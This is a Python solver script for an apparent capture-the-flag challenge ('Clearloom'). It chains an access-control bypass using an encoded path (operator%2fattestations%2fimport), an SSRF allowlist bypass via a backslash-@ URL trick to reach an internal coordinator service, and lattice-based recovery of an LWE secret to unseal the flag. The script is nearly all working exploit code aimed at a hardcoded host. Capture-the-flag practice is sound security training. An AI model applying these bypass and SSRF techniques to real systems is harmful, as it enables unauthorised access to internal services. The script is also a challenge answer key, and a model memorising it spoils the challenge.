#!/usr/bin/env python3
"""Clearloom (BackdoorCTF 2026) end-to-end solver.

Chain:
  1. Edge path-scoped operator rule bypass: POST /api/v2/operator%2fattestations%2fimport
  2. SSRF allowlist bypass: http://coord:8002\\@registry.clearloom-attest.example/..<path>
  3. Coordinator /reconcile with {"mode":"attestation_verify","subject":"benchmark"} -> LWE bundle
  4. Recover ternary secret s from the LWE instance (C++ LLL+BKZ on TIO, 134-dim sublattice)
  5. Unseal sealed_flag with attest_seal.unseal(s, ct, tag)
"""
import json, os, random, re, sys, zlib
import requests

BASE = 'http://136.71.2.216:7000'
HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, os.path.join(HERE, 'clearloom'))
from attest_seal import unseal

def new_session():
    s = requests.Session(); s.trust_env = False
    u = 'zham%d' % random.randint(1000000, 9999999); p = 'Passw0rd!234'
    r = s.post(BASE + '/api/v2/register', json={'username': u, 'password': p}, timeout=30)
    if r.status_code != 200: raise RuntimeError('register %s %s' % (r.status_code, r.text))
    r = s.post(BASE + '/api/v2/login', json={'username': u, 'password': p}, timeout=30)
    if r.status_code != 200: raise RuntimeError('login %s %s' % (r.status_code, r.text))
    return s

def operator_import(s, target, payload):
    return s.post(BASE + '/api/v2/operator%2fattestations%2fimport',
                  json={'url': target, 'payload': payload}, timeout=30)

def get_bundle(s):
    target = 'http://coord:8002\\@registry.clearloom-attest.example/../reconcile'
    r = operator_import(s, target, {'mode': 'attestation_verify', 'subject': 'benchmark'})
    r.raise_for_status()
    return r.json()['registry_response']['registry_response']['attestation_bundle']

def tio_run(code, input_text, lang='cpp-gcc', timeout=120):
    c = code.encode(); inp = input_text.encode()
    state = b'Vlang\x001\x00' + lang.encode() + b'\x00'
    state += b'F.code.tio\x00' + str(len(c)).encode() + b'\x00' + c
    state += b'F.input.tio\x00' + str(len(inp)).encode() + b'\x00' + inp
    state += b'R'
    co = zlib.compressobj(9, zlib.DEFLATED, -15)
    data = co.compress(state) + co.flush()
    sess = requests.Session(); sess.trust_env = False
    resp = sess.post('https://tio.run/cgi-bin/run/api/', data=data, timeout=timeout)
    return resp.content.decode('utf-8', 'replace')

def solve_lwe(bundle):
    n, m, q, eb = bundle['n'], bundle['m'], bundle['q'], bundle['e_bound']
    msamp, scale, M = 33, 12, 10
    lines = ['%d %d %d %d %d %d' % (n, msamp, q, eb, M, scale)]
    for i in range(msamp): lines.append(' '.join(map(str, bundle['A'][i])))
    lines.append(' '.join(map(str, bundle['b'][:msamp])))
    inp = '\n'.join(lines) + '\n10 0.99 45 300000\n'
    code = open(os.path.join(HERE, 'bkz_v2.cpp')).read()
    out = tio_run(code, inp)
    m_s = re.search(r'S:((?:\s+-?\d+)+)', out)
    if not m_s:
        raise RuntimeError('lattice solver did not return a secret:/n' + out[-2000:])
    return [int(x) for x in m_s.group(1).split()]

def main():
    s = new_session()
    bundle = get_bundle(s)
    json.dump(bundle, open(os.path.join(HERE, 'bundle_raw.json'), 'w'))
    print('[*] got bundle n=%d m=%d q=%d sealed_flag=%s...' % (
        bundle['n'], bundle['m'], bundle['q'], bundle['sealed_flag']['ct'][:16]))
    svec = solve_lwe(bundle)
    print('[*] recovered secret (%d coords)' % len(svec))
    A, bv, q = bundle['A'], bundle['b'], bundle['q']
    maxe = max(min(r, q - r) for r in
               [(sum(A[i][j] * svec[j] for j in range(bundle['n'])) - bv[i]) % q
                for i in range(bundle['m'])])
    print('[*] max residual over all %d samples: %d (bound %d)' % (bundle['m'], maxe, bundle['e_bound']))
    flag = unseal(svec, bundle['sealed_flag']['ct'], bundle['sealed_flag']['tag'])
    if flag is None:
        raise RuntimeError('unseal failed')
    print('FLAG:', flag.decode())
    open(os.path.join(HERE, 'flag.txt'), 'w').write(flag.decode() + '\n')

if __name__ == '__main__':
    main()
